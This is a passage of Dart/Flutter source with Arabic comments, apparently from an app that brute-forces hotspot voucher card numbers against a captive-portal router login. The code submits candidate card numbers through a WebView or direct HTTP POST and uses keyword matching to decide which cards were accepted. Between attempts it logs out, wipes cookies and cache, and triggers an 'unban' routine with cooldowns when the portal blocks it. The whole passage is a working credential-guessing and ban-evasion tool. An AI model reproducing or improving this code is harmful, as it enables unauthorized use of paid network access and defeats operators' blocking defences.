        consecutiveErrors++;
        final message =
            'خطأ في الاتصال/البوابة أثناء [${_stepName(_currentStep)}]: $error (محاولة متعثرة $consecutiveErrors على الكرت $currentNumber)';
        onLog?.call('  ❌ $message');
        await db.setState('last_tested_number', currentNumber);

        if (_stopRequested) break;

        // إطلاق التنبيه الصوتي عند بلوغ الحد الأقصى للمحاولات المتعثرة دون تخطي
        if (config.maxConsecutiveErrors > 0 &&
            consecutiveErrors >= config.maxConsecutiveErrors &&
            consecutiveErrors % config.maxConsecutiveErrors == 0) {
          onLog?.call(
            '  🔔 تنبيه صوتي: تعثر مستمر ($consecutiveErrors أخطاء) على الكرت $currentNumber — الاستمرار في المحاولة دون تخطي.',
          );
          try {
            await soundPlayer.playAlert(isError: true, settings: config);
          } catch (e) {
            onLog?.call('  ⚠️ تعذر تشغيل صوت التنبيه: $e');
          }
        }

        if (_stopRequested) break;

        // تنفيذ فك الحظر إن كان مفعلاً
        if (!_stopRequested && config.unbanOnError && consecutiveErrors <= config.unbanMaxRetries) {
          _currentStep = HunterStep.unbanning;
          onStatusChange?.call(
            EngineStatus.unbanning,
            'جاري فك الحظر (محاولة $consecutiveErrors/${config.unbanMaxRetries})... 🔓',
          );
          onLog?.call('  🔓 تنفيذ فك الحظر $consecutiveErrors/${config.unbanMaxRetries}...');
          final result = await unbanHandler.performUnban(log: onLog);
          if (result['success'] == true) {
            unbanCount++;
            onStats?.call(currentNumber, totalAttempts, foundCount, unbanCount);
          }
          if (_stopRequested) break;
          onStatusChange?.call(EngineStatus.running, 'استئناف الفحص بعد فك الحظر... 🚀');
        }

        if (_stopRequested) break;

        // فترة انتظار إجبارية قبل إعادة محاولة نفس الكرت
        final cooldownSec = config.unbanCooldown > 0 ? config.unbanCooldown : 2.0;
        await delayer.delay(Duration(milliseconds: (cooldownSec * 1000).toInt()));

        // cardCompleted يبقى false، والرقم currentNumber لا يتغير.
        // المحرك يستمر في إعادة محاولة نفس الخطوة على نفس الكرت.
      }
    }
    return succeeded;
  }

  void _setTerminalError(String message) {
    _terminalStatus = EngineStatus.error;
    _terminalStatusMessage = message;
    onStatusChange?.call(EngineStatus.error, message);
  }

  /// التحقق الصارم من جاهزية صفحة تسجيل الدخول النظيفة ومطابقة عناصر الـ DOM الحية (R3 & R4)
  Future<PageVerificationResult> _ensureCleanLoginPageReady({
    required SettingsModel config,
    required String loginUrl,
    required String logoutUrl,
    bool useFastLogout = false,
  }) async {
    // 1. فحص الاتصال الفعلي بالشبكة أولاً
    final isOnline = await connectivityChecker.isConnected(loginUrl);
    if (!isOnline) {
      return const PageVerificationResult(
        isReady: false,
        error: 'انقطاع الاتصال بالشبكة أو إيقاف الواي فاي',
        isNetworkError: true,
      );
    }

    if (config.useWebView && browserController != null) {
      // 2. التحقق من أن الصفحة الحالية ليست صفحة status سابقة
      final curUrl = await browserController!.currentUrl();
      if (_isStatusUrl(curUrl, loginUrl)) {
        onLog?.call(
          '  ⚠️ ما زال الراوتر يعتبر الجهاز متصلاً ($curUrl) — إرسال أمر الخروج ومسح الجلسة...',
        );
        final logoutConfirmed = useFastLogout
            ? (await _executeFastLogoutAndPurge(
                config: config,
                logoutUrl: logoutUrl,
                loginUrl: loginUrl,
                runGen: _runGeneration,
              )).$1
            : await _executeProperLogoutAndPurge(
                config: config,
                logoutUrl: logoutUrl,
                loginUrl: loginUrl,
              );
        if (!logoutConfirmed) {
          return const PageVerificationResult(
            isReady: false,
            error: 'تعذر تأكيد تسجيل الخروج السابق',
          );
        }
      }

      // 3. فحص عناصر شجرة الـ DOM الحية
      var dom = await browserController!.inspectLoginPage(
        expectedField: config.usernameField,
      );

      // إذا كشف فحص الـ DOM عن بقاء الجلسة نشطة في الراوتر
      if (dom.isStatusPage) {
        onLog?.call(
          '  ⚠️ كشف فحص عناصر DOM عن بقاء الجلسة السابقة نشطة — تنفيذ دورة تسجيل الخروج...',
        );
        final logoutConfirmed = useFastLogout
            ? (await _executeFastLogoutAndPurge(
                config: config,
                logoutUrl: logoutUrl,
                loginUrl: loginUrl,
                runGen: _runGeneration,
              )).$1
            : await _executeProperLogoutAndPurge(
                config: config,
                logoutUrl: logoutUrl,
                loginUrl: loginUrl,
              );
        if (!logoutConfirmed) {
          return const PageVerificationResult(
            isReady: false,
            error: 'تعذر تأكيد تسجيل الخروج السابق',
          );
        }
        dom = await browserController!.inspectLoginPage(
          expectedField: config.usernameField,
        );
      }

      // إذا كانت الصفحة غير جاهزة أو ليست صفحة الدخول، نعيد تحميل صفحة الدخول النظيفة
      if (!dom.isReady || !_isLoginUrl(dom.url, loginUrl)) {
        await _cleanBrowserData();
        await browserController!.loadUrl(loginUrl);
        await delayer.delay(const Duration(milliseconds: 1500));
        dom = await browserController!.inspectLoginPage(
          expectedField: config.usernameField,
        );
      }

      if (dom.isOfflinePage) {
        return const PageVerificationResult(
          isReady: false,
          error: 'المتصفح يعرض صفحة انقطاع الشبكة (ERR_INTERNET_DISCONNECTED)',
          isNetworkError: true,
        );
      }

      if (dom.isStatusPage) {
        return const PageVerificationResult(
          isReady: false,
          error: 'ما زالت الجلسة مسجلة في الراوتر (صفحة status)',
          isNetworkError: false,
        );
      }

      if (!dom.isReady) {
        // التحقق من حالة الشبكة في حال عدم جاهزية الـ DOM
        final stillOnline = await connectivityChecker.isConnected(loginUrl);
        if (!stillOnline) {
          return const PageVerificationResult(
            isReady: false,
            error: 'انقطاع الاتصال بالشبكة أو إيقاف الواي فاي أثناء تحميل صفحة الدخول',
            isNetworkError: true,
          );
        }
        return PageVerificationResult(
          isReady: false,
          error: dom.reason ?? 'عناصر صفحة الدخول مفقودة من شجرة DOM',
          isNetworkError: false,
        );
      }

      return PageVerificationResult(isReady: true, url: dom.url);
    } else {
      // الفحص المباشر عبر HTTP
      try {
        final res = await httpClient.get(loginUrl);
        if (res.statusCode != 200) {
          return PageVerificationResult(
            isReady: false,
            error: 'استجابة البوابة غير صحيحة (رمز: ${res.statusCode})',
            isNetworkError: false,
          );
        }

        var body = res.data.toString().toLowerCase();
        if (_isStatusBody(body)) {
          onLog?.call(
            '  ⚠️ ما زال الراوتر يعرض جلسة نشطة عبر HTTP — إرسال أمر الخروج ومسح الجلسة...',
          );
          final logoutConfirmed = await _executeProperLogoutAndPurge(
            config: config,
            logoutUrl: logoutUrl,
            loginUrl: loginUrl,
          );
          if (!logoutConfirmed) {
            return const PageVerificationResult(
              isReady: false,
              error: 'تعذر تأكيد تسجيل الخروج السابق عبر HTTP',
            );
          }
          final postLogoutRes = await httpClient.get(loginUrl);
          final postBody = postLogoutRes.data.toString().toLowerCase();
          if (_isStatusBody(postBody)) {
            return const PageVerificationResult(
              isReady: false,
              error: 'فشل إنهاء الجلسة السابقة على الراوتر عبر HTTP',
              isNetworkError: false,
            );
          }
          body = postBody;
        }

        if (!body.contains('<input') && !body.contains('name=')) {
          return const PageVerificationResult(
            isReady: false,
            error: 'صفحة الدخول لا تحتوي على حقول نموذج تسجيل الدخول',
            isNetworkError: false,
          );
        }

        return PageVerificationResult(isReady: true, url: loginUrl);
      } catch (e) {
        return PageVerificationResult(
          isReady: false,
          error: 'فشل الوصول لصفحة الدخول عبر HTTP: $e',
          isNetworkError: true,
        );
      }
    }
  }

  /// إرسال بيانات الدخول عبر المتصفح أو الطلب المباشر
  Future<void> _submitCredentials({
    required SettingsModel config,
    required String loginUrl,
    required String username,
  }) async {
    final speedFieldName = config.speedField.trim().isNotEmpty
        ? config.speedField.trim()
        : SettingsModel.defaultSpeedField;
    final effectiveSpeed =
        config.enableConnectionSpeed ? config.connectionSpeedValue.trim() : '';

    if (config.useWebView && browserController != null) {
      final success = await browserController!.submitCredentials(
        username: username,
        password: config.customPassword,
        usernameField: config.usernameField,
        passwordField: config.passwordField,
        speedField: speedFieldName,
        speedValue: effectiveSpeed,
        injectSaleem: config.injectSaleem,
        injectSaveUsername: config.injectSaveUsername,
        usePopupSubmit: config.usePopupSubmit,
      );
      if (!success) {
        throw Exception('فشل حقن بيانات الاعتماد في نموذج تسجيل الدخول');
      }
    } else {
      final Map<String, dynamic> data = {config.usernameField: username};
      if (config.customPassword.isNotEmpty) {
        data[config.passwordField] = config.customPassword;
      }
      if (effectiveSpeed.isNotEmpty) {
        data[speedFieldName] = effectiveSpeed;
        if (speedFieldName.toLowerCase() != 'domain') {
          data['domain'] = effectiveSpeed;
        }
      }

      // إرسال طلب POST وحفظ الاستجابة للتحقق منها في الخطوة التالية دون تكرار
      _lastHttpResponse = await httpClient.post(loginUrl, data: data);
    }
  }

  /// التحقق الموضوعي الصارم من نتيجة تسجيل الدخول
  Future<LoginVerificationResult> _verifyLoginResult({
    required SettingsModel config,
    required String loginUrl,
    bool fastMode = false,
    int? runGen,
  }) async {
    final effectiveGen = runGen ?? _runGeneration;
    if (config.useWebView && browserController != null) {
      final startTime = DateTime.now();
      final postWaitMs =
          (config.postNavWait > 0 ? config.postNavWait * 1000 : 3000).toInt();
      final totalWaitMs = config.navTimeout > postWaitMs
          ? config.navTimeout
          : postWaitMs;
      final timeout = Duration(milliseconds: totalWaitMs);

      // انتظار أولي: سريع (350ms) في الوضع السريع أو مرتبط بـ postNavWait في الوضع المحافظ
      final initialDelayMs = fastMode
          ? 350
          : (postWaitMs * 0.35).clamp(400, 2500).toInt();
      final pollInterval = fastMode
          ? const Duration(milliseconds: 220)
          : const Duration(milliseconds: 300);
      await delayer.delay(Duration(milliseconds: initialDelayMs));
      if (_isCancelled(effectiveGen)) {
        return const LoginVerificationResult.inconclusive(
          error: 'تم إيقاف الفحص بناءً على طلب المستخدم',
        );
      }

      while (DateTime.now().difference(startTime) < timeout &&
          !_isCancelled(effectiveGen)) {
        await delayer.delay(pollInterval);
        if (_isCancelled(effectiveGen)) {
          return const LoginVerificationResult.inconclusive(
            error: 'تم إيقاف الفحص بناءً على طلب المستخدم',
          );
        }

        // فحص انقطاع الشبكة أثناء التحقق
        final isOnline = await connectivityChecker.isConnected(loginUrl);
        if (_isCancelled(effectiveGen)) {
          return const LoginVerificationResult.inconclusive(
            error: 'تم إيقاف الفحص بناءً على طلب المستخدم',
          );
        }
        if (!isOnline) {
          return const LoginVerificationResult.inconclusive(
            error: 'انقطع الاتصال بالشبكة أثناء انتظار نتيجة الفحص',
          );
        }

        final curUrl = await browserController!.currentUrl();

        // 1. مؤشرات النجاح بالرابط
        if (_isStatusUrl(curUrl, loginUrl)) {
          final snap = await browserController!.extractPortalSnapshot();
          return LoginVerificationResult.success(curUrl, portalSnapshot: snap);
        }

        // 2. فحص عناصر DOM الحية
        final dom = await browserController!.inspectLoginPage(
          expectedField: config.usernameField,
        );

        if (dom.isOfflinePage) {
          return const LoginVerificationResult.inconclusive(
            error: 'تعذر الاتصال بالبوابة (صفحة انقطاع الشبكة)',
          );
        }

        if (dom.isStatusPage && _isStatusUrl(dom.url, loginUrl)) {
          final snap = await browserController!.extractPortalSnapshot();
          return LoginVerificationResult.success(
            curUrl.isNotEmpty ? curUrl : dom.url,
            portalSnapshot: snap,
          );
        }

        // 3. فحص رسائل الخطأ أو الرفض الصريح أو رسائل التنبيه المستلمة عبر JS alert
        final lastAlert = browserController!.lastAlertMessage ?? '';
        final rawBody = (await browserController!.runJavaScriptReturningResult(
          '(document.body ? document.body.innerText : "") + " " + (document.title || "")',
        )).toString();
        final combinedText = '$rawBody $lastAlert';

        if (_isPortalHostUrl(curUrl, loginUrl) &&
            _isSuccessBody(combinedText)) {
          final snap = await browserController!.extractPortalSnapshot() ??
              CardPortalSnapshot.tryParseFromText(rawBody);
          return LoginVerificationResult.success(
            curUrl.isNotEmpty ? curUrl : '$loginUrl/status',
            portalSnapshot: snap,
          );
        }

        // 4. إذا ظهرت رسالة خطأ أو رفض صريح (سواء بالصفحة أو alert)
        if (_isRejectionBody(combinedText)) {
          return LoginVerificationResult.definitiveFailure(
            curUrl.isNotEmpty ? curUrl : loginUrl,
          );
        }

        // 5. إذا أعيد تحميل صفحة الدخول وعاد حقل الإدخال فارغاً بعد إرسال النموذج
        // (معناه أن البوابة استقبلت الكرت، رفضته، وأعادت توجيه المستخدم لصفحة الدخول مجدداً)
        if (_isLoginUrl(curUrl, loginUrl) &&
            dom.isReady &&
            dom.hasUsernameInput &&
            dom.hasSubmitButton) {
          return LoginVerificationResult.definitiveFailure(curUrl);
        }
      }

      // إذا طُلب الإيقاف أثناء الانتظار، نخرج فوراً دون تسجيل نتيجة خاطئة
      if (_isCancelled(effectiveGen)) {
        return const LoginVerificationResult.inconclusive(
          error: 'تم إيقاف الفحص بناءً على طلب المستخدم',
        );
      }

      // إذا انتهت المهلة دون حسم: فحص أخير دقيق لـ DOM
      final finalUrl = await browserController!.currentUrl();
      if (_isStatusUrl(finalUrl, loginUrl)) {
        final snap = await browserController!.extractPortalSnapshot();
        return LoginVerificationResult.success(finalUrl, portalSnapshot: snap);
      }

      final domFinal = await browserController!.inspectLoginPage(
        expectedField: config.usernameField,
      );
      if (domFinal.isStatusPage && _isStatusUrl(domFinal.url, loginUrl)) {
        final snap = await browserController!.extractPortalSnapshot();
        return LoginVerificationResult.success(finalUrl, portalSnapshot: snap);
      }

      final lastAlertFinal = browserController!.lastAlertMessage ?? '';
      final rawBodyFinal =
          (await browserController!.runJavaScriptReturningResult(
            '(document.body ? document.body.innerText : "") + " " + (document.title || "")',
          )).toString();
      final combinedFinal = '$rawBodyFinal $lastAlertFinal';

      if (_isPortalHostUrl(finalUrl, loginUrl) &&
          _isSuccessBody(combinedFinal)) {
        final snap = await browserController!.extractPortalSnapshot() ??
            CardPortalSnapshot.tryParseFromText(rawBodyFinal);
        return LoginVerificationResult.success(finalUrl, portalSnapshot: snap);
      }

      if (_isRejectionBody(combinedFinal) ||
          (_isLoginUrl(finalUrl, loginUrl) &&
              domFinal.isReady &&
              domFinal.hasUsernameInput)) {
        return LoginVerificationResult.definitiveFailure(finalUrl);
      }

      // انتهاء المهلة دون رد قطعي يعتبر غير محسوم (R2: يُحظر تخطي الكرت أو اعتباره فاشلاً على التأخر)
      return const LoginVerificationResult.inconclusive(
        error: 'انتهت مهلة انتظار نتيجة الفحص دون رد قطعي من البوابة',
      );
    } else {
      // التحقق الموضوعي من استجابة HTTP المستلمة في الخطوة السابقة دون إرسال طلب مكرر
      final response = _lastHttpResponse;
      if (response == null) {
        return const LoginVerificationResult.inconclusive(
          error: 'لم يتم استلام استجابة HTTP',
        );
      }

      final statusCode = response.statusCode;
      final location = response.headerLocation ?? '';
      final body = response.data.toString().toLowerCase();

      // إعادة التوجيه (301/302/303):
      // إذا وجه لصفحة status -> نجاح
      // إذا أعاد التوجيه لصفحة login -> الكرت غير صحيح (رفض صريح)
      if (statusCode == 302 || statusCode == 303 || statusCode == 301) {
        if (location.isNotEmpty) {
          final resolvedLocation = Uri.parse(loginUrl)
              .resolve(location)
              .toString();
          if (_isStatusUrl(resolvedLocation, loginUrl)) {
            return LoginVerificationResult.success(resolvedLocation);
          }
          if (_isLoginUrl(resolvedLocation, loginUrl)) {
            return LoginVerificationResult.definitiveFailure(resolvedLocation);
          }
        }
      }

      // استجابة 200
      if (statusCode == 200) {
        if (_isSuccessBody(body)) {
          final snap = CardPortalSnapshot.tryParseFromText(
            response.data.toString(),
          );
          return LoginVerificationResult.success(
            location.isNotEmpty ? location : '$loginUrl/status',
            portalSnapshot: snap,
          );
        }
        if (_isRejectionBody(body) ||
            body.contains(config.usernameField.toLowerCase())) {
          return LoginVerificationResult.definitiveFailure(loginUrl);
        }
        return const LoginVerificationResult.inconclusive(
          error: 'استجابة HTTP 200 غير محسومة (لا تحتوي على تأكيد نجاح أو رفض)',
        );
      }

      // أي رمز حالة آخر (408، 429، 500، 502، إلخ) هو خطأ اتصال/بوابة وليس فشل كرت
      return LoginVerificationResult.inconclusive(
        error: 'رمز استجابة الراوتر غير محسوم: $statusCode',
      );
    }
  }

  /// مسار خروج سريع يعتمد على GET /logout وتأكيد «تم تسجيل الخروج بنجاح» + deleteAllCookies
  /// ثم التحميل المباشر لصفحة الدخول والتحقق التكيّفي من الـ DOM دون نوم ثابت لـ postNavWait.
  Future<(bool, CardPortalSnapshot?)> _executeFastLogoutAndPurge({
    required SettingsModel config,
    required String logoutUrl,
    required String loginUrl,
    required int runGen,
  }) async {
    CardPortalSnapshot? logoutSnapshot;
    if (_isCancelled(runGen)) return (false, null);

    try {
      if (config.useWebView && browserController != null) {
        // 1. إرسال فورم الخروج مباشرة (GET http://a.com/logout)
        await browserController!.executeLogout();

        // 2. انتظار تكيّفي قصير حتى تأكيد صفحة /logout («تم تسجيل الخروج بنجاح»)
        bool logoutPageConfirmed = false;
        for (int attempt = 0; attempt < 12 && !_isCancelled(runGen); attempt++) {
          await delayer.delay(const Duration(milliseconds: 200));
          if (_isCancelled(runGen)) return (false, logoutSnapshot);
          if (await browserController!.isLogoutConfirmedPage()) {
            logoutPageConfirmed = true;
            logoutSnapshot ??= await browserController!.extractPortalSnapshot();
            break;
          }
          final cur = await browserController!.currentUrl();
          if (cur.toLowerCase().contains('/logout')) {
            logoutPageConfirmed = true;
            logoutSnapshot ??= await browserController!.extractPortalSnapshot();
            break;
          }
        }

        if (_isCancelled(runGen)) return (false, logoutSnapshot);

        // إذا لم يُؤكّد النقر الانتقال لـ /logout، ننتقل مباشرةً لرابط الخروج
        if (!logoutPageConfirmed) {
          await browserController!.loadUrl(logoutUrl);
          for (int attempt = 0; attempt < 8 && !_isCancelled(runGen); attempt++) {
            await delayer.delay(const Duration(milliseconds: 200));
            if (await browserController!.isLogoutConfirmedPage()) {
              logoutSnapshot ??=
                  await browserController!.extractPortalSnapshot();
              break;
            }
          }
        }

        if (_isCancelled(runGen)) return (false, logoutSnapshot);

        // 3. مسح الكوكيز وبيانات الجلسة والانتقال مباشرة إلى صفحة الدخول
        await _cleanBrowserData();
        await browserController!.loadUrl(loginUrl);

        // 4. انتظار تكيّفي حتى جاهزية حقل تسجيل الدخول (بدلاً من الانتظار الثابت 7+ ثوانٍ)
        for (int attempt = 0; attempt < 15 && !_isCancelled(runGen); attempt++) {
          await delayer.delay(const Duration(milliseconds: 200));
          if (_isCancelled(runGen)) return (false, logoutSnapshot);
          final curUrl = await browserController!.currentUrl();
          final dom = await browserController!.inspectLoginPage(
            expectedField: config.usernameField,
          );
          if (_isLoginUrl(curUrl, loginUrl) &&
              _isLoginUrl(dom.url, loginUrl) &&
              dom.isReady &&
              !dom.isOfflinePage &&
              !dom.isStatusPage &&
              dom.hasUsernameInput &&
              dom.hasSubmitButton) {
            return (true, logoutSnapshot);
          }
        }
      } else {
        // مسار HTTP السريع: GET /logout ثم التحقق الفوري من /login
        final logoutRes = await httpClient.get(logoutUrl);
        logoutSnapshot = CardPortalSnapshot.tryParseFromText(
          logoutRes.data.toString(),
        );
        if (_isCancelled(runGen)) return (false, logoutSnapshot);

        final loginRes = await httpClient.get(loginUrl);
        final body = loginRes.data.toString().toLowerCase();
        if (loginRes.statusCode == 200 &&
            !_isStatusBody(body) &&
            body.contains('<input') &&
            body.contains('name=')) {
          return (true, logoutSnapshot);
        }
      }
    } catch (_) {}

    if (_isCancelled(runGen)) return (false, logoutSnapshot);

    // تراجع آمن للخروج المحافظ إذا لم يتأكد الخروج السريع
    final fallbackOk = await _executeProperLogoutAndPurge(
      config: config,
      logoutUrl: logoutUrl,
      loginUrl: loginUrl,
    );
    return (fallbackOk, logoutSnapshot);
  }

  /// تنفيذ دورة تسجيل الخروج الصارمة وتطهير الجلسة بالكامل مع تكرار المحاولة حتى التأكيد (R3)
  Future<bool> _executeProperLogoutAndPurge({
    required SettingsModel config,
    required String logoutUrl,
    required String loginUrl,
  }) async {
    final eraseLogoutUrl = logoutUrl.contains('?')
        ? '$logoutUrl&erase-cookie=1'
        : '$logoutUrl?erase-cookie=1';
    final cooldownMs =
        (config.postNavWait > 0 ? config.postNavWait * 1000 : 1500).toInt();

    while (!_stopRequested) {
      try {
        if (config.useWebView && browserController != null) {
          await browserController!.executeLogout();
          await delayer.delay(const Duration(milliseconds: 600));
          await browserController!.loadUrl(eraseLogoutUrl);
          await delayer.delay(const Duration(milliseconds: 600));
          await _cleanBrowserData();
          await delayer.delay(Duration(milliseconds: cooldownMs));
          await browserController!.loadUrl(loginUrl);
          await delayer.delay(const Duration(seconds: 1));

          if (_stopRequested) return false;
          if (!await connectivityChecker.isConnected(loginUrl)) {
            onLog?.call(
              '  ⚠️ تعذر تأكيد صفحة الدخول بعد تسجيل الخروج: الاتصال غير متاح — إعادة المحاولة...',
            );
            await delayer.delay(const Duration(seconds: 2));
            continue;
          }

          final currentUrl = await browserController!.currentUrl();
          final dom = await browserController!.inspectLoginPage(
            expectedField: config.usernameField,
          );
          final loginPageConfirmed =
              _isLoginUrl(currentUrl, loginUrl) &&
              _isLoginUrl(dom.url, loginUrl) &&
              dom.isReady &&
              !dom.isOfflinePage &&
              !dom.isStatusPage &&
              dom.hasUsernameInput &&
              dom.hasSubmitButton;
          if (!loginPageConfirmed) {
            onLog?.call(
              '  ⚠️ لم تؤكد البوابة صفحة دخول نظيفة بعد تسجيل الخروج '
              '(url=$currentUrl, reason=${dom.reason ?? 'unconfirmed'}) — إعادة محاولة الخروج...',
            );
            await delayer.delay(const Duration(seconds: 1));
            continue;
          }
          return true;
        }

        await httpClient.get(logoutUrl);
        await httpClient.get(eraseLogoutUrl);
        await delayer.delay(Duration(milliseconds: cooldownMs));
        if (_stopRequested) return false;
        if (!await connectivityChecker.isConnected(loginUrl)) {
          onLog?.call(
            '  ⚠️ تعذر تأكيد صفحة الدخول بعد تسجيل الخروج: الاتصال غير متاح — إعادة المحاولة...',
          );
          await delayer.delay(const Duration(seconds: 2));
          continue;
        }

        final response = await httpClient.get(loginUrl);
        final body = response.data.toString().toLowerCase();
        final loginPageConfirmed =
            response.statusCode == 200 &&
            !_isStatusBody(body) &&
            body.contains('<input') &&
            body.contains('name=');
        if (!loginPageConfirmed) {
          onLog?.call(
            '  ⚠️ لم تؤكد استجابة البوابة صفحة دخول نظيفة بعد تسجيل الخروج '
            '(HTTP ${response.statusCode}) — إعادة محاولة الخروج...',
          );
          await delayer.delay(const Duration(seconds: 1));
          continue;
        }
        return true;
      } catch (error) {
        onLog?.call('  ⚠️ تعذر التحقق من تسجيل الخروج: $error — إعادة المحاولة...');
        await delayer.delay(const Duration(seconds: 2));
      }
    }
    return false;
  }

  /// تطهير كافة الكوكيز والذاكرة المؤقتة وبيانات التخزين
  Future<void> _cleanBrowserData() async {
    if (browserController != null) {
      await browserController!.clearCookies();
      await browserController!.clearLocalStorage();
      await browserController!.clearCache();
    }
  }

  /// فحص مرن لرابط تسجيل الدخول
  bool _isLoginUrl(String url, [String? portalUrl]) {
    if (url.isEmpty) return false;
    try {
      final uri = Uri.parse(url);
      if (portalUrl != null && !_isPortalHostUrl(url, portalUrl)) return false;
      final path = uri.path.toLowerCase();
      return path.isEmpty || path == '/' || path.contains('login');
    } catch (_) {
      return false;
    }
  }

  /// فحص مرن لرابط صفحة الحالة status
  bool _isStatusUrl(String url, [String? portalUrl]) {
    if (url.isEmpty) return false;
    try {
      final uri = Uri.parse(url);
      if (portalUrl != null && !_isPortalHostUrl(url, portalUrl)) return false;
      return uri.pathSegments.any(
        (segment) => segment.toLowerCase() == 'status',
      );
    } on FormatException {
      return false;
    }
  }

  bool _isPortalHostUrl(String url, String portalUrl) {
    try {
      final uri = Uri.parse(url);
      final safePortal = portalUrl.contains('://')
          ? portalUrl
          : 'http://$portalUrl';
      final portalUri = Uri.parse(safePortal);
      return uri.host.isNotEmpty &&
          portalUri.host.isNotEmpty &&
          uri.host.toLowerCase() == portalUri.host.toLowerCase();
    } on FormatException {
      return false;
    }
  }

  /// فحص نص الصفحة للتأكد من احتوائها على مؤشرات نجاح الجلسة
  bool _isSuccessBody(String body) {
    final lower = body.toLowerCase();
    return lower.contains('logged in') ||
        lower.contains('session active') ||
        lower.contains('الوقت المتبقي') ||
        lower.contains('التحميل المتبقي') ||
        lower.contains('اضغط هنا لتسجيل الخروج');
  }

  /// فحص نص الصفحة لمؤشرات جلسة status نشطة
  bool _isStatusBody(String body) {
    final lower = body.toLowerCase();
    return lower.contains('logged in') ||
        lower.contains('session active') ||
        lower.contains('الوقت المتبقي') ||
        lower.contains('اضغط هنا لتسجيل الخروج');
  }

  /// فحص نص الصفحة للتأكد من مؤشرات الرفض الصريح للكرت
  bool _isRejectionBody(String body) {
    final lower = body.toLowerCase();
    return lower.contains('invalid') ||
        lower.contains('error') ||
        lower.contains('failed') ||
        lower.contains('failure') ||
        lower.contains('rejected') ||
        lower.contains('user not found') ||
        lower.contains('unknown user') ||
        lower.contains('wrong password') ||
        lower.contains('expired') ||
        lower.contains('خطأ') ||
        lower.contains('غير صحيح') ||
        lower.contains('غير صحيحة') ||
        lower.contains('اسم المستخدم غير صحيح') ||
        lower.contains('كلمة المرور غير صحيحة') ||
        lower.contains('كرت غير صالح') ||
        lower.contains('الكرت غير صالح') ||
        lower.contains('كرت غير موجود') ||
        lower.contains('الكرت غير موجود') ||
        lower.contains('انتهت صلاحية') ||
        lower.contains('انتهى رصيد') ||
        lower.contains('الرصيد منتهي') ||
        lower.contains('فشل تسجيل الدخول') ||
        lower.contains('فشل');
  }

  /// اسم وصفي للخطوة الحالية في آلة الحالة
  String _stepName(HunterStep step) {
    switch (step) {
      case HunterStep.idle:
        return 'جاهز';
      case HunterStep.checkingConnectivity:
        return 'فحص الاتصال الفعلي بالشبكة';
      case HunterStep.preparingLoginPage:
        return 'التحقق من صفحة الدخول والـ DOM';
      case HunterStep.submittingLogin:
        return 'إرسال بيانات الكرت';
      case HunterStep.verifyingResult:
        return 'التحقق من نتيجة الدخول';
      case HunterStep.handlingSuccess:
        return 'تسجيل الكرت المكتشف';
      case HunterStep.loggingOutAndPurging:
        return 'تسجيل الخروج ومسح الجلسة';
      case HunterStep.unbanning:
        return 'فك الحظر';
    }
  }
}
